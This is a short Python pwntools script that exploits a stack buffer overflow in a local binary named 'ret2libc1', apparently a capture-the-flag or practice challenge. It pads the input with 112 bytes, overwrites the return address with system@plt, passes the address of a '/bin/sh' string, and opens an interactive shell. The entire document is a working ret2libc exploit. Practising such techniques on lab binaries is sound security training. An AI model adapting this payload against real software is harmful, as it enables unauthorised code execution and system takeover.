
from pwn import *

context.arch = 'i386'

p = process('./ret2libc1')

system_plt = 0x08048460
binsh_addr = 0x08048720

payload = b'A' * 112
payload += p32(system_plt)
payload += b'BBBB'
payload += p32(binsh_addr)

p.sendline(payload)
p.interactive()
